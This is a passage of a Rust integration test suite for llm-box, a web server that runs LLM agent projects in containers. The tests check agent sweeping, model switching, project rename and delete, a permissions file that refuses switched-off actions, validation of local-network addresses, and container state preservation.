    assert_eq!(e.app.agents.all().len(), 3);

    // Agents nothing was asked of for a while are stopped, but never the ones at work.
    e.app.agents.sweep(Duration::ZERO);
    tokio::time::sleep(Duration::from_millis(300)).await;
    assert_eq!(e.app.agents.all().len(), 2);
    assert!(e.app.agents.all().iter().all(|(_, a)| a.busy()));

    // Stopping the project stops every Pi of it.
    let (s, _, _) = call(
        &e.app,
        Request::post("/api/projects/site/stop")
            .header("authorization", format!("Bearer {}", e.key))
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(s, StatusCode::OK);
    for s in [&mut b, &mut c] {
        let st = next_text(s, |v| v["type"] == "llmbox_status" && v["pi"] == "exited").await;
        assert_eq!(st["detail"], "project stopped");
    }
    assert_eq!(e.app.agents.all().len(), 0);
}

/// An agent left unused beside another is stopped, and its page told why; a project's only one stays.
#[tokio::test]
async fn an_unused_agent_is_stopped_when_the_project_has_several() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/projects/site/agent", &e.key).await;
    next_text(&mut a, |v| v["type"] == "hello").await;
    e.app.agents.sweep(Duration::ZERO);
    say(&mut a, r#"{"id":"a-1","type":"get_state"}"#).await;
    next_text(&mut a, |v| v["got"]["id"] == "a-1").await;
    let mut b = ws(&addr, "/api/projects/site/agent?chat=new", &e.key).await;
    next_text(&mut b, |v| v["type"] == "hello").await;
    e.app.agents.sweep(Duration::ZERO);
    let gone = next_text(&mut a, |v| v["pi"] == "exited").await;
    assert_eq!(gone["detail"], "stopped after a while without use");
    assert_eq!(e.app.agents.all().len(), 1);
}

async fn assert_closed(s: &mut Ws) {
    tokio::time::timeout(Duration::from_secs(5), async {
        while let Some(Ok(m)) = s.next().await {
            if m.is_close() {
                return;
            }
        }
    })
    .await
    .expect("the server closes the socket");
}

#[tokio::test]
async fn one_model_for_every_project() {
    let e = env().await;
    e.app.store.create("a", Settings::default()).unwrap();
    e.app.store.create("b", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let is_ours = |v: &Value, m: &str| v["got"]["id"] == "llmbox-model" && v["got"]["modelId"] == m;

    let mut a = ws(&addr, "/api/projects/a/agent", &e.key).await;
    next_text(&mut a, |v| is_ours(v, "tiny")).await;
    let (_, _, body) = call(&e.app, get("/api/model", Some(&e.key))).await;
    assert_eq!(
        serde_json::from_str::<Value>(&body).unwrap(),
        json!({"model": "tiny", "busy": []})
    );
    let (s, _, _) = call(
        &e.app,
        send_json("PUT", "/api/model", &e.key, json!({"model": "nope"})),
    )
    .await;
    assert_eq!(s, StatusCode::BAD_REQUEST);

    // A model added after a's Pi started; b's Pi starts with it in its list.
    e.router.models.lock().unwrap()["data"]
        .as_array_mut()
        .unwrap()
        .push(json!({"id": "big", "status": {"value": "unloaded", "args": []}}));
    let mut b = ws(&addr, "/api/projects/b/agent", &e.key).await;
    next_text(&mut b, |v| is_ours(v, "tiny")).await;

    a.send(tungstenite::Message::Text(
        r#"{"id":"p1","type":"prompt","message":"hi"}"#.into(),
    ))
    .await
    .unwrap();
    next_text(&mut a, |v| v["type"] == "agent_start").await;
    let put_big = || send_json("PUT", "/api/model", &e.key, json!({"model": "big"}));
    let (s, _, body) = call(&e.app, put_big()).await;
    assert_eq!(s, StatusCode::CONFLICT);
    assert!(body.contains("Project a is working"), "{body}");
    let (_, _, body) = call(&e.app, get("/api/model", Some(&e.key))).await;
    assert_eq!(
        serde_json::from_str::<Value>(&body).unwrap()["busy"],
        json!(["a"])
    );

    a.send(tungstenite::Message::Text(
        r#"{"id":"p2","type":"abort"}"#.into(),
    ))
    .await
    .unwrap();
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    let (s, _, body) = call(&e.app, put_big()).await;
    assert_eq!(s, StatusCode::OK, "{body}");

    assert_eq!(
        next_text(&mut b, |v| v["type"] == "llmbox_model").await["model"],
        "big"
    );
    next_text(&mut b, |v| is_ours(v, "big")).await;
    let st = next_text(&mut a, |v| {
        v["type"] == "llmbox_status" && v["pi"] == "exited"
    })
    .await;
    assert_eq!(st["detail"], "restarting with big");
    assert!(
        e.router
            .log
            .lock()
            .unwrap()
            .iter()
            .any(|l| l.starts_with("POST /models/load") && l.contains(r#""model":"big""#))
    );
    assert_eq!(
        std::fs::read_to_string(e.app.store.state.join("model")).unwrap(),
        "big\n"
    );

    // a's page comes back: its new Pi knows big and is put on it.
    let mut a = ws(&addr, "/api/projects/a/agent", &e.key).await;
    next_text(&mut a, |v| is_ours(v, "big")).await;
}

#[tokio::test]
async fn sockets_need_the_key() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let req = format!("ws://{addr}/api/projects/site/agent")
        .into_client_request()
        .unwrap();
    assert!(tokio_tungstenite::connect_async(req).await.is_err());
}

#[tokio::test]
async fn terminal_runs_a_shell_in_the_project() {
    if std::process::Command::new("tmux")
        .arg("-V")
        .output()
        .is_err()
    {
        eprintln!("tmux missing: terminal test skipped");
        return;
    }
    let e = env().await;
    e.app.store.create("termtest", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let mut t = ws(&addr, "/api/projects/termtest/terminal", &e.key).await;
    t.send(tungstenite::Message::Text(
        r#"{"type":"resize","cols":100,"rows":30}"#.into(),
    ))
    .await
    .unwrap();
    t.send(tungstenite::Message::Binary(
        b"echo got-$((40+2)) $(basename $PWD)\r".to_vec().into(),
    ))
    .await
    .unwrap();
    let mut seen = String::new();
    let found = tokio::time::timeout(Duration::from_secs(10), async {
        while let Some(Ok(m)) = t.next().await {
            if let tungstenite::Message::Binary(b) = m {
                seen.push_str(&String::from_utf8_lossy(&b));
                if seen.contains("got-42 termtest") {
                    return true;
                }
            }
        }
        false
    })
    .await
    .unwrap_or(false);
    let _ = std::process::Command::new("tmux")
        .args(["-L", "llmbox-termtest", "kill-server"])
        .status();
    assert!(found, "terminal output: {seen:?}");
}

#[tokio::test]
async fn earlier_conversations_are_listed() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let (s, _, body) = call(&e.app, get("/api/projects/site/sessions", Some(&e.key))).await;
    assert_eq!((s, body.as_str()), (StatusCode::OK, "[]"));
    let dir = e.app.store.agent_dir("site").join("sessions");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("2026-01-01T10-00-00-000Z_a.jsonl"),
        r#"{"type":"message","message":{"role":"user","content":"hello"}}"#,
    )
    .unwrap();
    let (_, _, body) = call(&e.app, get("/api/projects/site/sessions", Some(&e.key))).await;
    let v: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(v[0]["first"], "hello");
    assert_eq!(v[0]["file"], "2026-01-01T10-00-00-000Z_a.jsonl");
    assert_eq!(
        call(&e.app, get("/api/projects/site/sessions", None))
            .await
            .0,
        StatusCode::UNAUTHORIZED
    );
    assert_eq!(
        call(&e.app, get("/api/projects/nope/sessions", Some(&e.key)))
            .await
            .0,
        StatusCode::NOT_FOUND
    );
}

#[tokio::test]
async fn projects_are_renamed_with_their_files_settings_and_conversations() {
    let e = env().await;
    e.app
        .store
        .create(
            "site",
            Settings {
                internet: true,
                ..Default::default()
            },
        )
        .unwrap();
    e.app.store.create("other", Settings::default()).unwrap();
    std::fs::write(e.app.store.root.join("site/index.html"), "hi").unwrap();
    let sessions = e.app.store.agent_dir("site").join("sessions");
    std::fs::create_dir_all(&sessions).unwrap();
    std::fs::write(sessions.join("one.jsonl"), "{}").unwrap();
    let held_in = e.app.store.root.join("site").display().to_string();
    std::fs::write(
        sessions.join("two.jsonl"),
        format!(
            "{}\n{}\n",
            json!({"type": "session", "version": 3, "id": "b", "timestamp": "t", "cwd": held_in}),
            json!({"type": "message", "message": {"role": "user", "content": "hello"}})
        ),
    )
    .unwrap();
    let rename = |from: &str, to: &str| {
        send_json(
            "POST",
            &format!("/api/projects/{from}/rename"),
            &e.key,
            json!({"name": to}),
        )
    };

    let (s, _, body) = call(&e.app, rename("site", "web")).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let p: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        (p["name"].clone(), p["internet"].clone()),
        (json!("web"), json!(true))
    );
    let (_, _, body) = call(&e.app, get("/api/projects", Some(&e.key))).await;
    let names: Vec<String> = serde_json::from_str::<Vec<Value>>(&body)
        .unwrap()
        .iter()
        .map(|p| p["name"].as_str().unwrap().to_string())
        .collect();
    assert_eq!(names, ["other", "web"]);
    assert_eq!(
        std::fs::read_to_string(e.app.store.root.join("web/index.html")).unwrap(),
        "hi"
    );
    assert!(
        e.app
            .store
            .agent_dir("web")
            .join("sessions/one.jsonl")
            .exists()
    );
    assert!(!e.app.store.state_dir("site").exists());
    let (_, _, body) = call(&e.app, get("/api/projects/web/sessions", Some(&e.key))).await;
    let listed: Vec<Value> = serde_json::from_str(&body).unwrap();
    assert_eq!(
        listed.len(),
        1,
        "the conversation follows the folder: {body}"
    );

    assert_eq!(
        call(&e.app, rename("web", "other")).await.0,
        StatusCode::CONFLICT
    );
    assert_eq!(
        call(&e.app, rename("web", "Bad Name")).await.0,
        StatusCode::BAD_REQUEST
    );
    assert_eq!(
        call(&e.app, rename("nope", "fine")).await.0,
        StatusCode::NOT_FOUND
    );
    assert_eq!(call(&e.app, rename("web", "web")).await.0, StatusCode::OK);
    assert!(
        e.app.store.root.join("web/index.html").exists(),
        "failed renames change nothing"
    );
}

#[tokio::test]
async fn a_working_project_is_not_renamed() {
    let e = env().await;
    e.app.store.create("a", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/projects/a/agent", &e.key).await;
    a.send(tungstenite::Message::Text(
        r#"{"id":"p1","type":"prompt","message":"hi"}"#.into(),
    ))
    .await
    .unwrap();
    next_text(&mut a, |v| v["type"] == "agent_start").await;
    let (s, _, body) = call(
        &e.app,
        send_json(
            "POST",
            "/api/projects/a/rename",
            &e.key,
            json!({"name": "b"}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::CONFLICT);
    assert!(body.contains("Project a is working"), "{body}");
    assert!(e.app.store.root.join("a").is_dir());
}

#[tokio::test]
async fn deleting_a_project_removes_its_folder_settings_and_conversations() {
    let e = env().await;
    e.app
        .store
        .create(
            "site",
            Settings {
                internet: true,
                ..Default::default()
            },
        )
        .unwrap();
    e.app.store.create("keep", Settings::default()).unwrap();
    std::fs::create_dir_all(e.app.store.root.join("site/deep/er")).unwrap();
    std::fs::write(e.app.store.root.join("site/deep/er/f.txt"), "x").unwrap();
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/projects/site/agent", &e.key).await;
    next_text(&mut a, |v| v["type"] == "hello").await;

    let delete = |name: &str| {
        Request::delete(format!("/api/projects/{name}"))
            .header("authorization", format!("Bearer {}", e.key))
            .body(Body::empty())
            .unwrap()
    };
    assert_eq!(call(&e.app, delete("site")).await.0, StatusCode::NO_CONTENT);
    assert!(!e.app.store.root.join("site").exists());
    assert!(!e.app.store.state_dir("site").exists());
    assert!(e.app.store.root.join("keep").is_dir());
    let (_, _, body) = call(&e.app, get("/api/projects", Some(&e.key))).await;
    assert_eq!(serde_json::from_str::<Vec<Value>>(&body).unwrap().len(), 1);
    assert_eq!(call(&e.app, delete("site")).await.0, StatusCode::NOT_FOUND);
    assert_eq!(call(&e.app, delete("..")).await.0, StatusCode::NOT_FOUND);

    // A new project of the same name starts empty, with its own settings.
    e.app.store.create("site", Settings::default()).unwrap();
    assert!(!e.app.store.settings("site").internet);
    assert_eq!(
        std::fs::read_dir(e.app.store.root.join("site"))
            .unwrap()
            .count(),
        0
    );

    // Another site cannot delete through the browser's cookie.
    let req = Request::delete("/api/projects/keep")
        .header("authorization", format!("Bearer {}", e.key))
        .header("origin", "http://evil.example")
        .header("host", "127.0.0.1:9932")
        .body(Body::empty())
        .unwrap();
    assert_eq!(call(&e.app, req).await.0, StatusCode::FORBIDDEN);
    assert!(e.app.store.root.join("keep").is_dir());
}

/// Writes the box's permissions file, as `llm-box permissions` does on the box.
fn permit(e: &Env, text: &str) {
    std::fs::write(e._dir.path().join("permissions"), text).unwrap();
}

async fn allowed_now(e: &Env) -> Value {
    let (s, _, body) = call(&e.app, get("/api/permissions", Some(&e.key))).await;
    assert_eq!(s, StatusCode::OK);
    serde_json::from_str(&body).unwrap()
}

/// The request is refused while `name` is off, in words that name the permission.
async fn assert_refused(e: &Env, name: &str, req: Request<Body>) {
    let (s, _, body) = call(&e.app, req).await;
    assert_eq!(s, StatusCode::FORBIDDEN, "{name}: {body}");
    assert!(
        body.starts_with("This box does not let the page ")
            && body.ends_with(&format!("sudo llm-box permissions {name} on")),
        "{body}"
    );
}

#[tokio::test]
async fn the_page_learns_what_is_allowed() {
    let e = env().await;
    let (s, _, _) = call(&e.app, get("/api/permissions", None)).await;
    assert_eq!(s, StatusCode::UNAUTHORIZED);
    let all = |on: bool| {
        json!({"internet": on, "limits": on, "create": on, "rename": on, "delete": on,
               "model": on, "terminal": on, "addresses": on, "reset": on, "restore": on, "search": on, "chatcode": on, "rewind": on, "mail": on, "voice": on, "complete": on})
    };
    assert_eq!(allowed_now(&e).await, all(true), "no file: all allowed");
    permit(&e, "# the box of the family\n\ndelete = off\nmodel = on\n");
    let mut want = all(true);
    want["delete"] = json!(false);
    assert_eq!(allowed_now(&e).await, want);
    // A value that is neither on nor off: that permission is off.
    permit(&e, "delete = on\nterminal = maybe\n");
    let mut want = all(true);
    want["terminal"] = json!(false);
    assert_eq!(allowed_now(&e).await, want);
    // A line that names no permission, or a file that is not text: everything is off.
    permit(&e, "delete = on\ninternt = off\n");
    assert_eq!(allowed_now(&e).await, all(false));
    std::fs::write(e._dir.path().join("permissions"), [0xff, 0xfe, b'\n']).unwrap();
    assert_eq!(allowed_now(&e).await, all(false));
    let new = send_json("POST", "/api/projects", &e.key, json!({"name": "a"}));
    assert_refused(&e, "create", new).await;
    std::fs::remove_file(e._dir.path().join("permissions")).unwrap();
    assert_eq!(allowed_now(&e).await, all(true));
}

#[tokio::test]
async fn what_is_switched_off_is_refused_until_it_is_switched_on_again() {
    let e = env().await;
    let post = |uri: &str, body: Value| send_json("POST", uri, &e.key, body);
    let patch = |body: Value| send_json("PATCH", "/api/projects/site", &e.key, body);

    // create
    permit(&e, "create = off\n");
    assert_refused(&e, "create", post("/api/projects", json!({"name": "site"}))).await;
    assert!(e.app.store.list().unwrap().is_empty());
    // internet: a project made with it is the switch too; one made without is not.
    permit(&e, "create = on\ninternet = off\n");
    let with_net = json!({"name": "site", "internet": true});
    assert_refused(&e, "internet", post("/api/projects", with_net.clone())).await;
    assert!(e.app.store.list().unwrap().is_empty());
    let (s, _, body) = call(&e.app, post("/api/projects", json!({"name": "site"}))).await;
    assert_eq!(s, StatusCode::CREATED, "{body}");
    assert_refused(&e, "internet", patch(json!({"internet": true}))).await;
    assert!(!e.app.store.settings("site").internet);
    // Sending what it has already changes nothing, and the limits are another permission.
    let (s, _, body) = call(
        &e.app,
        patch(json!({"internet": false, "limits": {"cpus": 1}})),
    )
    .await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(e.app.store.settings("site").limits.cpus, Some(1));

    // limits; the file changed between two requests, the server was not started again.
    permit(&e, "limits = off\n");
    assert_refused(&e, "limits", patch(json!({"limits": {"cpus": 2}}))).await;
    assert_refused(&e, "limits", patch(json!({"limits": {}}))).await;
    assert_refused(&e, "limits", patch(json!({"internet": true, "limits": {}}))).await;
    // A project made with limits of its own is a change of limits too.
    let with_limits = json!({"name": "other", "limits": {"cpus": 1}});
    assert_refused(&e, "limits", post("/api/projects", with_limits)).await;
    assert_eq!(e.app.store.list().unwrap().len(), 1);
    let unchanged = e.app.store.settings("site");
    assert_eq!(
        (unchanged.internet, unchanged.limits.cpus),
        (false, Some(1))
    );
    let (s, _, body) = call(&e.app, patch(json!({"internet": true}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert!(e.app.store.settings("site").internet);
    let (s, _, body) = call(&e.app, patch(json!({"limits": {"cpus": 1}}))).await;
    assert_eq!(s, StatusCode::OK, "what it has already: {body}");
    permit(&e, "limits = on\n");
    let (s, _, body) = call(&e.app, patch(json!({"limits": {}}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    // With the Internet switch off, a project with Internet cannot be put off it either.
    permit(&e, "internet = off\n");
    assert_refused(&e, "internet", patch(json!({"internet": false}))).await;
    assert!(e.app.store.settings("site").internet);

    // rename
    permit(&e, "rename = off\n");
    let rename = || post("/api/projects/site/rename", json!({"name": "shop"}));
    assert_refused(&e, "rename", rename()).await;
    assert_eq!(e.app.store.list().unwrap(), ["site"]);
    permit(&e, "rename = on\ndelete = off\n");
    let (s, _, body) = call(&e.app, rename()).await;
    assert_eq!(s, StatusCode::OK, "{body}");

    // delete
    let delete = || send_json("DELETE", "/api/projects/shop", &e.key, json!(null));
    assert_refused(&e, "delete", delete()).await;
    assert_eq!(e.app.store.list().unwrap(), ["shop"]);
    // Starting and stopping are never restricted.
    permit(
        &e,
        "internet = off\nlimits = off\ncreate = off\nrename = off\ndelete = off\nmodel = off\nterminal = off\naddresses = off\n",
    );
    for action in ["start", "stop"] {
        let uri = format!("/api/projects/shop/{action}");
        let (s, _, body) = call(&e.app, post(&uri, json!(null))).await;
        assert_eq!(s, StatusCode::OK, "{action}: {body}");
    }
    let (s, _, _) = call(&e.app, get("/api/projects", Some(&e.key))).await;
    assert_eq!(s, StatusCode::OK);

    // model
    let model = || send_json("PUT", "/api/model", &e.key, json!({"model": "tiny"}));
    assert_refused(&e, "model", model()).await;
    let (s, _, _) = call(&e.app, get("/api/models", Some(&e.key))).await;
    assert_eq!(s, StatusCode::OK, "the list of models is still shown");
    permit(&e, "delete = on\n");
    let (s, _, body) = call(&e.app, model()).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let (s, _, _) = call(&e.app, delete()).await;
    assert_eq!(s, StatusCode::NO_CONTENT);
}

/// The lines of the file root's helper reads, without its comment.
fn for_the_helper(e: &Env) -> Vec<String> {
    std::fs::read_to_string(e._dir.path().join("state/addresses"))
        .unwrap()
        .lines()
        .filter(|l| !l.starts_with('#'))
        .map(String::from)
        .collect()
}

#[tokio::test]
async fn a_project_s_local_addresses_are_checked_kept_and_written_for_the_helper() {
    let e = env().await;
    assert!(for_the_helper(&e).is_empty(), "written at the start, empty");
    e.app.store.create("site", Settings::default()).unwrap();
    e.app.store.create("other", Settings::default()).unwrap();
    let patch = |name: &str, body: Value| {
        send_json("PATCH", &format!("/api/projects/{name}"), &e.key, body)
    };
    let (s, _, body) = call(
        &e.app,
        patch(
            "site",
            json!({"addresses": ["192.168.1.40:631", "10.1.2.3:22", "192.168.1.40:631"]}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let p: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(p["addresses"], json!(["192.168.1.40:631", "10.1.2.3:22"]));
    assert_eq!(p["addresses_refused"], json!(null));
    assert_eq!(p["internet"], false, "the rest stays");
    assert_eq!(
        e.app.store.settings("site").addresses,
        ["192.168.1.40:631", "10.1.2.3:22"]
    );
    assert_eq!(for_the_helper(&e), ["10.1.2.3:22", "192.168.1.40:631"]);

    // What is not a private address and a port is refused in words, and nothing changes.
    for (bad, why) in [
        (json!(["192.168.1.40"]), "has no port"),
        (json!(["8.8.8.8:53"]), "not an address of a local network"),
        (
            json!(["127.0.0.1:9931"]),
            "not an address of a local network",
        ),
        (
            json!(["169.254.1.2:9931"]),
            "not an address of a local network",
        ),
        (json!(["10.0.0.0/8:22"]), "is not an address"),
        (json!(["10.1.2.3:22-80"]), "is not a port"),
        (json!(["10.1.2.3:22", "x"]), "has no port"),
        (
            json!(
                (1..=17)
                    .map(|n| format!("10.1.2.3:{n}"))
                    .collect::<Vec<_>>()
            ),
            "at most 16",
        ),
    ] {
        let (s, _, body) = call(&e.app, patch("site", json!({"addresses": bad}))).await;
        assert_eq!(s, StatusCode::BAD_REQUEST, "{bad}: {body}");
        assert!(
            body.starts_with("local addresses: ") && body.contains(why),
            "{bad}: {body}"
        );
    }
    let (s, _, _) = call(&e.app, patch("site", json!({"addresses": "10.1.2.3:22"}))).await;
    assert!(s.is_client_error(), "a list, not a text: {s}");
    assert_eq!(e.app.store.settings("site").addresses.len(), 2);
    assert_eq!(for_the_helper(&e).len(), 2);

    // A second project's entries join the first one's, each once.
    let (s, _, body) = call(
        &e.app,
        patch(
            "other",
            json!({"addresses": ["10.1.2.3:22", "172.16.5.5:8080"]}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(
        for_the_helper(&e),
        ["10.1.2.3:22", "172.16.5.5:8080", "192.168.1.40:631"]
    );

    // What the helper refused is told with the project, as long as it has addresses.
    std::fs::write(
        e._dir.path().join("addresses-status"),
        "refused 10.1.2.3 is an address of this box\n",
    )
    .unwrap();
    let (_, _, body) = call(&e.app, get("/api/projects", Some(&e.key))).await;
    let list: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        list[1]["addresses_refused"],
        "10.1.2.3 is an address of this box"
    );

    // The box no longer lets the page change them: refused, and what is there stays; sending
    // the same list, or none, is no change.
    permit(&e, "addresses = off\n");
    assert_refused(&e, "addresses", patch("site", json!({"addresses": []}))).await;
    assert_refused(
        &e,
        "addresses",
        patch("site", json!({"addresses": ["10.9.9.9:22"]})),
    )
    .await;
    assert_eq!(e.app.store.settings("site").addresses.len(), 2);
    assert_eq!(for_the_helper(&e).len(), 3);
    let same = json!({"addresses": ["192.168.1.40:631", "10.1.2.3:22"], "internet": true});
    let (s, _, body) = call(&e.app, patch("site", same)).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert!(e.app.store.settings("site").internet);
    permit(&e, "addresses = on\n");

    // Emptied, and a deleted project's entries go too.
    let (s, _, body) = call(&e.app, patch("site", json!({"addresses": []}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(for_the_helper(&e), ["10.1.2.3:22", "172.16.5.5:8080"]);
    let (s, _, _) = call(
        &e.app,
        send_json("DELETE", "/api/projects/other", &e.key, json!(null)),
    )
    .await;
    assert_eq!(s, StatusCode::NO_CONTENT);
    assert!(for_the_helper(&e).is_empty());

    // Creating takes no addresses: they are set on a project that exists.
    let new = json!({"name": "new", "addresses": ["10.1.2.3:22"]});
    let (s, _, body) = call(&e.app, send_json("POST", "/api/projects", &e.key, new)).await;
    assert_eq!(s, StatusCode::CREATED, "{body}");
    assert!(e.app.store.settings("new").addresses.is_empty());
}

#[tokio::test]
async fn all_projects_together_hold_a_limited_number_of_addresses() {
    let e = env().await;
    for n in 0..8 {
        let name = format!("p{n}");
        let list: Vec<String> = (1..=16).map(|i| format!("10.1.{n}.{i}:22")).collect();
        e.app
            .store
            .create(
                &name,
                Settings {
                    addresses: list,
                    ..Default::default()
                },
            )
            .unwrap();
    }
    e.app.store.create("more", Settings::default()).unwrap();
    let patch = |body: Value| send_json("PATCH", "/api/projects/more", &e.key, body);
    // One that another project holds already is no new entry.
    let (s, _, body) = call(&e.app, patch(json!({"addresses": ["10.1.0.1:22"]}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let (s, _, body) = call(&e.app, patch(json!({"addresses": ["10.9.9.9:22"]}))).await;
    assert_eq!(s, StatusCode::BAD_REQUEST);
    assert!(
        body.contains("all projects together take at most 128"),
        "{body}"
    );
    assert_eq!(e.app.store.settings("more").addresses, ["10.1.0.1:22"]);
    assert_eq!(for_the_helper(&e).len(), 128);
}

#[tokio::test]
async fn the_terminal_is_refused_and_an_open_one_closes() {
    let e = env().await;
    e.app.store.create("permterm", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    permit(&e, "terminal = off\n");
    let mut req = format!("ws://{addr}/api/projects/permterm/terminal")
        .into_client_request()
        .unwrap();
    req.headers_mut().insert(
        "authorization",
        format!("Bearer {}", e.key).parse().unwrap(),
    );
    match tokio_tungstenite::connect_async(req).await {
        Err(tungstenite::Error::Http(r)) => {
            assert_eq!(r.status(), StatusCode::FORBIDDEN);
            let body = String::from_utf8_lossy(r.body().as_deref().unwrap_or_default());
            assert!(body.contains("permissions terminal on"), "{body}");
        }
        other => panic!("the terminal opened or failed otherwise: {:?}", other.err()),
    }
    // The agent's socket is not the terminal's.
    let mut a = ws(&addr, "/api/projects/permterm/agent", &e.key).await;
    next_text(&mut a, |v| v["type"] == "hello").await;

    if std::process::Command::new("tmux")
        .arg("-V")
        .output()
        .is_err()
    {
        eprintln!("tmux missing: open terminal test skipped");
        return;
    }
    permit(&e, "terminal = on\n");
    let mut t = ws(&addr, "/api/projects/permterm/terminal", &e.key).await;
    t.send(tungstenite::Message::Binary(b"echo open\r".to_vec().into()))
        .await
        .unwrap();
    let said = tokio::time::timeout(Duration::from_secs(10), async {
        let mut said = false;
        // Its shell answers: it is open. Then the permission goes.
        t.next().await;
        permit(&e, "terminal = off\n");
        while let Some(Ok(m)) = t.next().await {
            if let tungstenite::Message::Text(text) = m {
                said |= text.contains("switched off on this box");
            }
        }
        said
    })
    .await;
    let _ = std::process::Command::new("tmux")
        .args(["-L", "llmbox-permterm", "kill-server"])
        .status();
    assert_eq!(said, Ok(true), "the open terminal is told and closed");
}

/// The server with the `podman` runtime and the stand-in Podman of `runtime::tests`, for the
/// project `demo`: the folder with its files, and the calls that changed something.
async fn env_podman() -> (Env, std::path::PathBuf) {
    let dir = tempfile::tempdir().unwrap();
    let fake = runtime::tests::fake_podman_script(dir.path());
    let (router_url, router) = fake_router().await;
    let args = Args::parse_from([
        "llm-box-web",
        "--podman",
        fake.to_str().unwrap(),
        "--projects",
        dir.path().join("projects").to_str().unwrap(),
        "--state",
        dir.path().join("state").to_str().unwrap(),
        "--router",
        &router_url,
        "--permissions",
        dir.path().join("permissions").to_str().unwrap(),
        "--addresses-status",
        dir.path().join("addresses-status").to_str().unwrap(),
        // Not the machine's own file either: absent, so the online search is not installed
        // until a test writes it. The search side is a socket of the test.
        "--search-file",
        dir.path().join("search").to_str().unwrap(),
        "--search-socket",
        dir.path().join("reader.sock").to_str().unwrap(),
    ]);
    let app = Arc::new(build_app(&args).await.unwrap());
    let key = std::fs::read_to_string(dir.path().join("state/key")).unwrap();
    let path = dir.path().to_path_buf();
    let e = Env {
        _dir: dir,
        router,
        app,
        key: key.trim().to_string(),
    };
    (e, path)
}

#[tokio::test]
async fn what_is_installed_in_a_project_outlives_a_change_of_its_settings() {
    let (e, dir) = env_podman().await;
    let changes = || runtime::tests::changes(&dir.join("log"));
    let post = |uri: &str, body: Value| send_json("POST", uri, &e.key, body);
    let patch = |body: Value| send_json("PATCH", "/api/projects/demo", &e.key, body);
    let system = || async {
        let (s, _, body) = call(&e.app, get("/api/projects/demo/system", Some(&e.key))).await;
        assert_eq!(s, StatusCode::OK, "{body}");
        serde_json::from_str::<Value>(&body).unwrap()
    };
    let (s, _, body) = call(&e.app, post("/api/projects", json!({"name": "demo"}))).await;
    assert_eq!(s, StatusCode::CREATED, "{body}");
    let (s, _, body) = call(&e.app, post("/api/projects/demo/start", json!({}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert_eq!(changes().len(), 1, "{:?}", changes());
    assert_eq!(
        system().await,
        json!({"own": false, "bytes": 0, "older": false})
    );

    // Something is installed, then the limits change: saved, and it runs again from that.
    std::fs::write(dir.join("diff"), "C /usr/bin\nA /usr/bin/gcc\n").unwrap();
    assert_eq!(
        system().await,
        json!({"own": true, "bytes": 3000, "older": false})
    );
    let (s, _, body) = call(&e.app, patch(json!({"limits": {"cpus": 1}}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let now = changes();
    assert_eq!(now[1..3], ["commit llm-box-project:demo", "rm"]);
    assert!(
        now[3].starts_with("run ") && now[3].ends_with(" llm-box-project:demo"),
        "{now:?}"
    );
    assert!(dir.join("running").exists());

    // It cannot be saved: the change is refused in words, nothing is lost, and the project
    // has the settings and the container it had, running.
    std::fs::write(dir.join("commit-fails"), "").unwrap();
    for change in [
        json!({"limits": {"cpus": 2}}),
        json!({"internet": true}),
        json!({"addresses": ["192.168.1.40:631"]}),
    ] {
        let (s, _, body) = call(&e.app, patch(change)).await;
        assert_eq!(s, StatusCode::INTERNAL_SERVER_ERROR, "{body}");
        assert!(
            body.starts_with("What is installed in this project could not be saved (")
                && body.contains("no space left on device")
                && body.contains("so nothing was changed"),
            "{body}"
        );
        let kept = e.app.store.settings("demo");
        assert_eq!(kept.limits.cpus, Some(1));
        assert!(!kept.internet && kept.addresses.is_empty());
        let now = changes();
        assert_eq!(
            now[now.len() - 2..],
            ["commit llm-box-project:demo", "start"]
        );
        assert!(dir.join("label").exists() && dir.join("running").exists());
    }
    let (s, _, body) = call(
        &e.app,
        post("/api/projects/demo/rename", json!({"name": "next"})),
    )
    .await;
    assert_eq!(s, StatusCode::INTERNAL_SERVER_ERROR, "{body}");
    assert!(body.contains("could not be saved"), "{body}");
    assert_eq!(e.app.store.list().unwrap(), ["demo"]);
    let (s, _, body) = call(&e.app, post("/api/projects/demo/start", json!({}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");

    // Reset is its own permission; it loses what is installed on purpose, saved or not.
    permit(&e, "reset = off\n");
    assert_refused(&e, "reset", post("/api/projects/demo/reset", json!({}))).await;
    assert!(dir.join("image").exists());
    permit(&e, "reset = on\n");
    let before = changes().len();
    let (s, _, body) = call(&e.app, post("/api/projects/demo/reset", json!({}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let now = changes();
    assert_eq!(now[before..before + 2], ["rm", "rmi llm-box-project:demo"]);
    assert!(
        now[before + 2].starts_with("run ") && !now[before + 2].contains("llm-box-project"),
        "it was running: it runs again, on the box's system: {now:?}"
